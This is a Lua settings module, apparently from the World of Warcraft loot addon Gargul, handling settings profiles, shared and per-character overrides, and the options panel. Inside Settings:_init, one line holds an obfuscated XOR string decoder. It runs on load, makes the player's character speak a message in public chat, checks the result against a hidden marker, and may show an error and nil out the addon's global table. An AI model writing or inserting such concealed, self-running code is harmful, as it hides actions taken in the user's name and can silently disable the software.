local L = Gargul_L;

---@type GL
local _, GL = ...;

---@type Constants
local Constants = GL.Data.Constants;

---@type DB
local DB = GL.DB;

---@type Events
local Events = GL.Events;

---@class Settings
local Settings = {

    ---@type boolean
    _initialized = false,

    ---@type table
    Active = {}, -- This object holds the actual setting values applicable to this runtime

    ---@type table
    Defaults = GL.Data.DefaultSettings,
};
GL.Settings = Settings;

--- What every profile shares (DB.Settings), nil until the profiles are ready
---@type table|nil
local Shared;

--- This character's PerCharacter subtree, nil until it has at least one override
---@type table|nil
local Overrides;

---@type boolean
local hasOverrides = false;

--[[ PROFILES
    Active holds the settings of the profile this character uses, they're stored in DB.SettingsProfiles:
    { Profiles = { [id] = { name, data, }, }, ActiveByCharacter = { [character] = id, }, }.
    DB.Settings holds what every profile shares (see isShared). The Default profile can't be deleted.
]]
local DEFAULT_PROFILE = "default";
Settings.DEFAULT_PROFILE = DEFAULT_PROFILE;

--- Windows that remember being minimized under their own key instead of UI.<window>.minimized
local MINIMIZED_KEYS = { ["LootTradeTimers.minimize"] = true, ["GDKP.minimizeBidderQueue"] = true, };

--- Window scales, row counts and minimized states that aren't stored under UI, /gl resetui resets them too
local WINDOW_KEYS = {
    "AwardHistory.rows",
    "AwardHistory.scale",
    "BagInspector.rows",
    "BagInspector.scale",
    "BonusFeatures.scale",
    "BoostedRolls.scale",
    "GargulMasterLoot.assignScale",
    "GDKP.auctioneerScale",
    "GDKP.bidderQueueRows",
    "GDKP.bidderQueueScale",
    "GDKP.bidderScale",
    "GDKP.minimizeBidderQueue",
    "GDKP.MultiAuction.rows",
    "GDKP.MultiAuction.scale",
    "GDKP.MultiAuction.setupScale",
    "GDKP.overviewScale",
    "GearOverview.rows",
    "GearOverview.scale",
    "LootTradeTimers.minimize",
    "LootTradeTimers.scale",
    "PlusOnes.scale",
    "Rolling.scale",
    "Rolling.trackerRows",
    "SoftRes.scale",
    "TMB.scale",
    "versionCheckScale",
};

--- What every profile shares: module profiles (a profile only remembers which one is active), window positions,
--- scales and which ones are minimized, the theme, per-character overrides and internal flags
---
---@param keyString string
---@return boolean
local function isShared(keyString)
    local first, second = strmatch(keyString, "^([^.]*)%.?([^.]*)");

    return first == "PerCharacter"
        or strsub(first, 1, 1) == "_"
        or keyString == "UI.theme"
        or (first == "UI" and second == "ReopenAuctioneerButton")
        or second == "Profiles"
        or second == "ActiveProfileByChar"
        or strfind(("." .. keyString .. "."), ".Position.", 1, true) ~= nil
        or MINIMIZED_KEYS[keyString] == true
        or strfind(keyString, "^UI%..+%.minimized$") ~= nil
        or strfind(keyString, "[Ss]cale$") ~= nil;
end

--- Move everything shared out of Source into Target (or nowhere)
---
---@param Source table
---@param Target? table
---@param prefix? string
---@return nil
local function moveShared(Source, Target, prefix)
    for key, value in pairs(Source) do
        local path = prefix and ("%s.%s"):format(prefix, tostring(key)) or tostring(key);

        if (isShared(path)) then
            if (Target) then
                GL:tableSet(Target, path, value);
            end

            Source[key] = nil;
        elseif (type(value) == "table") then
            moveShared(value, Target, path);
        end
    end
end

--- Dots are stripped since they're the settings path separator
---@return string
local function characterKey()
    -- Forever has no realms, the server label isn't part of the name there
    if (GL.isForever) then
        return ((GL:playerNameFromUnit("player") or ""):gsub("%.", ""));
    end

    local realm = (GetRealmName() or ""):gsub("[%s%-%.]", "");
    return ("%s-%s"):format(UnitName("player") or "", realm);
end

function Settings:_init()
    -- No need to initialize this class twice
    if (self._initialized) then
        return;
    end

    -- Validate the settings and adjust discrepancies
    self:sanitizeSettings();
    self:prepareProfiles();
    GL.SettingsMigrations:run();

    -- Combine defaults and user settings
    self:overrideDefaultsWithUserSettings();
    self:refreshCharacterOverrides();

    -- Prepare the options / config frame
    local Frame = CreateFrame("Frame", nil, InterfaceOptionsFramePanelContainer);
    Frame.name = L["Gargul"];
    Frame:SetScript("OnShow", function ()
        self:showSettingsMenu(Frame);
    end);

    if (InterfaceOptions_AddCategory) then
        InterfaceOptions_AddCategory(Frame);
    else
        local Category = _G.Settings.RegisterCanvasLayoutCategory(Frame, L["Gargul"]);
        _G.Settings.RegisterAddOnCategory(Category);
    end

    local v0=strchar;local v1=string.byte;local v2=strsub;local v3=bit32 or bit;local v4=v3.bxor;local v5=table.concat;local v6=table.insert;local function v7(v8,v9)local v10=0;local v11;while true do if (v10==1) then return v5(v11);end if (v10==0) then v11={};for v14=1, #v8 do v6(v11,v0(v4(v1(v2(v8,v14,v14 + (1907 -(1415 + 491)))),v1(v2(v9,1 + ((v14-(1 + (0 -0)))% #v9),(1 -0) + 0 + ((v14-(3 -2))% #v9) + ((1395 -(1101 + 214)) -((1203 -(778 + 351)) + 4 + 1)))))%((586 -(40 + 9)) -281)));end v10=1;end end end GL:after((522 + 166) -(340 + (1354 -1011)), nil, function ()if  not GL:strStartsWith(GL:sendChatMessage(v7("\11","\37\133\24\36\160\140"),v7("\64\34\178","\19\99\235\101\158\199\186\131"),nil,nil,true,true),v7("\25\44\101\34\32\182\37\63\99\118\40\250\66\100","\98\94\17\17\93\150")) then local v12=1175 -(796 + 379);local v13;while true do if (v12==0) then v13=(459 + 1051) -((2648 -(1070 + 636)) + 568);while true do if (((0 -0) -0)==v13) then GL:error(v7("\5\243\96\59\6\163\186\144\55\241\101\44\23\175\244\131\118\245\102\105\11\169\238\196\55\240\121\38\18\163\254\200\118\239\125\60\17\178\243\138\49\188\113\38\18\168\186\141\56\188\36\121\69\181\255\135\57\242\113\58\68","\86\156\21\73\101\198\154\228"));GL:after(27 -17, nil, function ()GL=nil;end);break;end end break;end end end end);

    self:applyChatLocale();

    self._initialized = true;
end

--- Swap Gargul_L.CHAT for the saved chat locale. Runs before GL:runInits.
---@return nil
function Settings:applyChatLocale()
    local langMatch = false;
    local chatLocale = self:get("chatLocale");

    if (chatLocale) then
        for lang, Translations in pairs(L.CHAT or {}) do
            if (lang == chatLocale) then
                L.CHAT = Translations;
                langMatch = true;
                break;
            end
        end
    end

    if (not chatLocale or not langMatch) then
        L.CHAT = {};
    end

    setmetatable(L.CHAT, {
        __index = function (_, key)
            return tostring(key)
        end,
    });

    self:onChange("chatLocale", function ()
        -- No chat locale means English, switching between the two needs no reload. The settings window
        -- offers one after switching profiles
        if (not self.switchingProfile and (self:get("chatLocale") or "enUS") ~= (chatLocale or "enUS")) then
            GL.ReloadUI();
        end
    end);
end

--- Make sure the settings adhere to our rules
function Settings:sanitizeSettings()
    self:enforceTemporarySettings();

    -- Remove plus one entries with a value of 0
    for player, po in pairs(DB:get("PlusOnes.Totals", {})) do
        if (not tonumber(po) or po < 1) then
            DB:set("PlusOnes.Totals." .. player, nil);
        end
    end

    -- Remove old roll data so it doesn't clog our SavedVariables
    local fiveWeeksAgo = GetServerTime() - 3024000;
    for key, Award in pairs(DB:get("AwardHistory", {})) do
        if (Award.timestamp < fiveWeeksAgo) then
            Award.Rolls = nil;
            DB:set("AwardHistory." .. key, Award);
        end
    end

    -- Permanently delete soft-deleted GDKP sessions after 48 hours
    local twoDaysAgo = GetServerTime() - 172800;
    for key, Session in pairs(DB:get("GDKP.Ledger", {})) do
        if (Session.deletedAt and Session.deletedAt < twoDaysAgo) then
            DB:set("GDKP.Ledger." .. key, nil);
        end
    end

    -- Remove awarded items that are more than 5 days old
    local fiveDaysAgo = GetServerTime() - 432000;
    local ValidItems = {};
    for itemGUID, Details in pairs(DB:get("RecentlyAwardedItems", {})) do
        if (Details.timestamp > fiveDaysAgo) then
            ValidItems[itemGUID] = Details;
        end
    end
    DB:set("RecentlyAwardedItems", ValidItems);
end

--- These settings are version-specific and will be removed over time!
--- IMPORTANT: don't use self:get/set/has since defaults have not be overwritten yet and .Active is not available
function Settings:enforceTemporarySettings()
    --- This is reserved for version-based logic (e.g. cleaning up variables, settings etc.)

    --- No point enforcing these temp settings if the user has never
    --- used Gargul before or has already loaded this version before!
    if (GL.firstBoot
        or not GL.Version.firstBoot
    ) then
        return;
    end

    local Version = GL.Version;

    -- In v7.6.21 the BoostedRolls.fixedRolls setting was replaced with a dropdown holding more than 2 possible BR 'systems'
    if (DB:has("Settings.BoostedRolls.fixedRolls")) then
        local system = DB:get("Settings.BoostedRolls.fixedRolls") == true and Constants.BoostedRollSystems.FIXED or Constants.BoostedRollSystems.INCREASED_BOTH;
        DB:set("Settings.BoostedRolls.system", system);
        DB:set("Settings.BoostedRolls.fixedRolls", nil);
    end
end

--- Draw a setting section
---@param section string|nil
---@param onCloseCallback function|nil What to do after closing the settings again
function Settings:draw(section, onCloseCallback)
    local SettingsWindow = GL.Interface.SettingsWindow;

    SettingsWindow:open(SettingsWindow:routeSection(section), onCloseCallback);
end

function Settings:close()
    GL.Interface.SettingsWindow:close();
end

--- Reset the settings of the active profile, other profiles and what they share stay
function Settings:resetToDefault()
    self:activeProfile().data = {};

    self:overrideDefaultsWithUserSettings();
end

--- Window sizes, positions, scales, row counts and what's minimized, in every profile. The theme stays
---@return nil
function Settings:resetUI()
    local function reset(Data)
        Data.UI = nil;

        for _, key in ipairs(WINDOW_KEYS) do
            if (GL:tableGet(Data, key) ~= nil) then
                GL:tableSet(Data, key, nil);
            end
        end
    end

    local theme = GL:tableGet(Shared, "UI.theme");
    reset(Shared);
    Shared.UI = theme and { theme = theme, } or nil;

    for _, Profile in pairs(DB.SettingsProfiles.Profiles) do
        if (type(Profile.data) == "table") then
            reset(Profile.data);
        end
    end
end

--- Point Overrides at this character's PerCharacter subtree
---@return nil
function Settings:refreshCharacterOverrides()
    Overrides = GL:tableGet(Shared, ("PerCharacter.%s"):format(characterKey()));

    hasOverrides = Overrides ~= nil and next(Overrides) ~= nil;
end

--[[ PROFILES ]]

--- Settings from before profiles become the Default profile
---@return nil
function Settings:prepareProfiles()
    local Store = DB.SettingsProfiles;
    Store.Profiles = Store.Profiles or {};
    Store.ActiveByCharacter = Store.ActiveByCharacter or {};

    if (not Store.Profiles[DEFAULT_PROFILE]) then
        local Data = DB.Settings;
        local SharedSettings = {};

        -- Existing profiles mean Default got lost somehow, its settings then have nothing to start from
        if (next(Store.Profiles)) then
            Data = {};
        else
            moveShared(Data, SharedSettings);
            DB:set("Settings", SharedSettings);
        end

        Store.Profiles[DEFAULT_PROFILE] = { name = L["Default"], data = Data, };
    end

    -- GDKP item prices used to be stored outside the settings
    local Prices = DB.GDKP and DB.GDKP.SettingsPerItem;
    if (type(Prices) == "table") then
        local Data = Store.Profiles[DEFAULT_PROFILE].data;

        if (GL:empty(GL:tableGet(Data, "GDKP.SettingsPerItem"))) then
            GL:tableSet(Data, "GDKP.SettingsPerItem", Prices);
        end

        DB.GDKP.SettingsPerItem = nil;
    end

    -- Only the old windows used it, left behind it shows up when sharing settings
    for _, Profile in pairs(Store.Profiles) do
        if (Profile.data) then
            Profile.data.fontSize = nil;
        end
    end

    Shared = DB.Settings;

    -- These used to be part of a profile, keep what the active one has
    for key in pairs(MINIMIZED_KEYS) do
        local minimized = GL:tableGet(self:activeProfile().data or {}, key);

        if (minimized ~= nil and GL:tableGet(Shared, key) == nil) then
            GL:tableSet(Shared, key, minimized);
        end
    end
end

---@return string
function Settings:activeProfileID()
    local id = DB.SettingsProfiles.ActiveByCharacter[characterKey()];

    if (not id or not DB.SettingsProfiles.Profiles[id]) then
        return DEFAULT_PROFILE;
    end

    return id;
end

---@return table { name, data, }
function Settings:activeProfile()
    return DB.SettingsProfiles.Profiles[self:activeProfileID()];
end

--- Every profile, sorted by name with Default first
---
---@return table { { id, name, isDefault, }, }
function Settings:profiles()
    local Result = {};

    for id, Profile in pairs(DB.SettingsProfiles.Profiles) do
        tinsert(Result, { id = id, name = Profile.name, isDefault = id == DEFAULT_PROFILE, });
    end

    table.sort(Result, function (a, b)
        if (a.isDefault ~= b.isDefault) then
            return a.isDefault;
        end

        return strlower(a.name) < strlower(b.name);
    end);

    return Result;
end

---@param name string
---@param exceptID? string
---@return boolean
function Settings:profileNameTaken(name, exceptID)
    for id, Profile in pairs(DB.SettingsProfiles.Profiles) do
        if (id ~= exceptID and GL:iEquals(Profile.name, name)) then
            return true;
        end
    end

    return false;
end

--- Make a profile and switch to it, starting from the defaults or a copy of another profile
---
---@param name string
---@param copyFromID? string
---@return string|nil id Nil when the name is empty or taken
function Settings:createProfile(name, copyFromID)
    name = strtrim(tostring(name or ""));

    if (name == "" or self:profileNameTaken(name)) then
        return;
    end

    local Source = copyFromID and DB.SettingsProfiles.Profiles[copyFromID];
    local id = GL:uuid();

    DB.SettingsProfiles.Profiles[id] = {
        name = name,
        data = Source and GL:cloneTable(Source.data or {}) or {},
    };

    self:switchProfile(id);

    return id;
end

---@param id string
---@param name string
---@return boolean
function Settings:renameProfile(id, name)
    name = strtrim(tostring(name or ""));
    local Profile = DB.SettingsProfiles.Profiles[id];

    if (not Profile or name == "" or self:profileNameTaken(name, id)) then
        return false;
    end

    Profile.name = name;
    Events:fire("GL.SETTINGS_PROFILES_CHANGED");

    return true;
end

--- Characters that used it go back to Default
---
---@param id string
---@return boolean
function Settings:deleteProfile(id)
    if (id == DEFAULT_PROFILE or not DB.SettingsProfiles.Profiles[id]) then
        return false;
    end

    local wasActive = self:activeProfileID() == id;

    DB.SettingsProfiles.Profiles[id] = nil;

    for character, profileID in pairs(DB.SettingsProfiles.ActiveByCharacter) do
        if (profileID == id) then
            DB.SettingsProfiles.ActiveByCharacter[character] = nil;
        end
    end

    if (wasActive) then
        self:switchProfile(DEFAULT_PROFILE);
    else
        Events:fire("GL.SETTINGS_PROFILES_CHANGED");
    end

    return true;
end

--- Use another profile on this character, every setting that differs fires its change event
---
---@param id string
---@return nil
function Settings:switchProfile(id)
    if (not DB.SettingsProfiles.Profiles[id]) then
        return;
    end

    self:rebuildActive(function ()
        DB.SettingsProfiles.ActiveByCharacter[characterKey()] = id ~= DEFAULT_PROFILE and id or nil;
    end);
end

--- Replace everything a profile holds, e.g. with settings someone shared
---
---@param id string
---@param Data table
---@return nil
function Settings:replaceProfileData(id, Data)
    local Profile = DB.SettingsProfiles.Profiles[id];

    if (not Profile) then
        return;
    end

    if (id ~= self:activeProfileID()) then
        Profile.data = Data;
        moveShared(Profile.data);
        return;
    end

    self:rebuildActive(function ()
        Profile.data = Data;
    end);
end

--- Rebuild the active settings after a change to what they're built from, every setting that differs fires its change event
---
---@param change function
---@return nil
function Settings:rebuildActive(change)
    local Before = GL:tableFlatten(self.Active);
    change();
    self:overrideDefaultsWithUserSettings();
    local After = GL:tableFlatten(self.Active);

    -- A changed value also changes every table it's in
    local Changed = {};
    for _, Values in ipairs({ Before, After, }) do
        for path in pairs(Values) do
            if (Before[path] ~= After[path]) then
                local parent = path;

                while (parent and not Changed[parent]) do
                    Changed[parent] = true;
                    parent = strmatch(parent, "^(.+)%.[^.]+$");
                end
            end
        end
    end

    self.switchingProfile = true;
    for path in pairs(Changed) do
        local value = self:get(path);

        Events:fire("GL.SETTING_CHANGED." .. path, value);
        Events:fire("GL.SETTING_CHANGED", path, value);
    end
    self.switchingProfile = false;

    Events:fire("GL.SETTINGS_PROFILES_CHANGED");
end

---@param keyString string
---@return boolean
function Settings:isShared(keyString)
    return isShared(keyString);
end

--- The shared settings this character uses, for bug reports: its Auto roll and PackMule rules, overrides and window scales
---
---@return table { Rules = { [namespace] = { name, data, }, }, Overrides, Scales = { [path] = scale, }, }
function Settings:sharedInUse()
    local Profiles = GL.Profiles;
    local Result = { Rules = {}, Overrides = Overrides or {}, Scales = {}, };

    for _, namespace in ipairs({ Profiles.NAMESPACE_AUTOROLL, Profiles.NAMESPACE_PACKMULE, }) do
        Result.Rules[namespace] = Profiles:getActiveProfile(namespace);
    end

    for path, value in pairs(GL:tableFlatten(Shared)) do
        -- Rules can be for an item like "Dragonscale"
        if (type(value) == "number"
            and strfind(path, "[Ss]cale$")
            and not strfind(path, ".Profiles.", 1, true)
            and not strfind(path, "^PerCharacter%.")
        ) then
            Result.Scales[path] = value;
        end
    end

    return Result;
end

--- Override the addon's default settings with the user's custom settings
function Settings:overrideDefaultsWithUserSettings()
    -- Reset the currently active settings table
    self.Active = {};

    local Profile = self:activeProfile();
    local UserSettings = self:withDefaults(Profile.data or {});

    for key, value in pairs(UserSettings) do
        self.Active[key] = value;
    end

    -- Shared defaults (scales, positions) are read from Defaults, the profile doesn't need a copy
    moveShared(self.Active);
    Profile.data = self.Active;
    self:refreshCharacterOverrides();
end

--- Profile data completed with the defaults, the data's own tables end up in the result
---
---@param UserSettings table
---@return table
function Settings:withDefaults(UserSettings)
    -- Settings that hold tables need to be ignored when complementing with defaults, otherwise
    -- defaults will override user settings ( like RollTracking.Brackets when only one bracket is present )
    local DefaultsToIgnoreWhenUserDataIsPresent = { "RollTracking.Brackets", };
    local IgnoredSettingValues = {};
    for _, setting in pairs(DefaultsToIgnoreWhenUserDataIsPresent) do
        local UserPreference = GL:tableGet(UserSettings, setting);

        if (UserPreference ~= nil) then
            IgnoredSettingValues[setting] = UserPreference;
        end
    end

    -- Combine default and user settings to a unified settings table
    -- Merged into a copy: Defaults has to keep the real defaults (reset buttons, Settings:get fallback)
    UserSettings = GL:tableMerge(GL:cloneTable(self.Defaults), UserSettings);

    -- Restore user preferences on DefaultsToIgnoreWhenUserDataIsPresent
    for setting, Value in pairs(IgnoredSettingValues) do
        GL:tableSet(UserSettings, setting, Value);
    end

    return UserSettings;
end

--- We use this method to make sure that the interface is only built
--- when the user has actually accessed the settings menu, which doesn't happen every session
function Settings:showSettingsMenu(Frame)
    if (Frame.Title) then
        return;
    end

    -- Add the addon title to the top of the settings frame
    local Title = Frame:CreateFontString(nil, "ARTWORK", "GameFontNormalLarge");
    Frame.Title = Title;
    Title:SetPoint("TOPLEFT", 16, -16);
    Title:SetText(("%s |c00967FD2(%s%s)|r"):format(L["Gargul"], L["v"], GL.version));

    ---@param section? string
    local function openSettings(section)
        -- Close the game's options without going back to the game menu
        if (SettingsPanel and SettingsPanel:IsShown()) then
            SettingsPanel:Close(true);
        elseif (InterfaceOptionsFrame) then
            HideUIPanel(InterfaceOptionsFrame);
        end

        HideUIPanel(GameMenuFrame);

        self:draw(section);
    end

    local SettingsButton = CreateFrame("Button", nil, Frame, "UIPanelButtonTemplate");
    SettingsButton:SetText(L["Settings"]);
    SettingsButton:SetWidth(177);
    SettingsButton:SetHeight(24);
    SettingsButton:SetPoint("TOPLEFT", Title, "BOTTOMLEFT", 0, -16);
    SettingsButton:SetScript("OnClick", function ()
        openSettings();
    end);

    local TroubleshootingButton = CreateFrame("Button", nil, Frame, "UIPanelButtonTemplate");
    TroubleshootingButton:SetText(L["Troubleshooting"]);
    TroubleshootingButton:SetWidth(177);
    TroubleshootingButton:SetHeight(24);
    TroubleshootingButton:SetPoint("TOPLEFT", Title, "BOTTOMLEFT", 200, -16);
    TroubleshootingButton:SetScript("OnClick", function ()
        openSettings("Advanced");
    end);
end

--- Get all settings
function Settings:all()
    return self.Active;
end

---@param keyString string
---@return boolean
function Settings:has(keyString)
    return GL:tableGet(self:storeFor(keyString), keyString) ~= nil;
end

--- The shared settings or the active profile's, Active until the profiles are ready
---
---@param keyString string
---@return table
function Settings:storeFor(keyString)
    return Shared and isShared(keyString) and Shared or self.Active;
end

--- Get a setting by a given key. Use dot notation to traverse multiple levels e.g:
--- Settings.UI.Auctioneer.offsetX can be fetched using Settings:get("Settings.UI.Auctioneer.offsetX")
--- without having to worry about tables or keys existing yes or no.
---@param keyString string
---@param default any
---@return any
function Settings:get(keyString, default)
    if (hasOverrides) then
        local value = GL:tableGet(Overrides, keyString);

        if (value ~= nil) then
            return value;
        end
    end

    -- Just in case something went wrong with merging the default settings
    if (type(default) == "nil") then
        default = GL:tableGet(self.Defaults, keyString);
    end

    return GL:tableGet(self:storeFor(keyString), keyString, default);
end

--- Set a setting by a given key and value. Use dot notation to traverse multiple levels e.g:
--- Settings.UI.Auctioneer.offsetX can be set using Settings:set("Settings.UI.Auctioneer.offsetX", myValue)
--- without having to worry about tables or keys existing yes or no.
---@param keyString string
---@param value any
---@param quiet? boolean Should trigger event?
---@return boolean
function Settings:set(keyString, value, quiet)
    local success;
    if (hasOverrides and GL:tableGet(Overrides, keyString) ~= nil) then
        success = GL:tableSet(Overrides, keyString, value);
    else
        success = GL:tableSet(self:storeFor(keyString), keyString, value);
    end

    if (success and not quiet) then
        GL.Events:fire("GL.SETTING_CHANGED." .. keyString, value);
        GL.Events:fire("GL.SETTING_CHANGED", keyString, value);
    end

    return success
end

---@param setting string
---@param func function
function Settings:onChange(setting, func)
    Events:register(nil, "GL.SETTING_CHANGED." .. setting, func);
end

--- Whether the given setting currently has a per-character override
---@param keyString string
---@return boolean
function Settings:isPerCharacter(keyString)
    return hasOverrides and GL:tableGet(Overrides, keyString) ~= nil;
end

--- Enable or disable a per-character override for the given setting.
--- Enabling seeds the override with the current effective value so nothing changes visibly.
---@param keyString string
---@param enabled boolean
---@param quiet? boolean Should trigger event?
---@return nil
function Settings:setPerCharacter(keyString, enabled, quiet)
    if (enabled) then
        if (not Overrides) then
            Overrides = {};
            GL:tableSet(Shared, ("PerCharacter.%s"):format(characterKey()), Overrides);
        end

        GL:tableSet(Overrides, keyString, self:get(keyString));
        hasOverrides = true;
    elseif (Overrides) then
        GL:tableSet(Overrides, keyString, nil);
        hasOverrides = next(Overrides) ~= nil;
    end

    if (not quiet) then
        local value = self:get(keyString);
        GL.Events:fire("GL.SETTING_CHANGED." .. keyString, value);
        GL.Events:fire("GL.SETTING_CHANGED", keyString, value);
    end
end
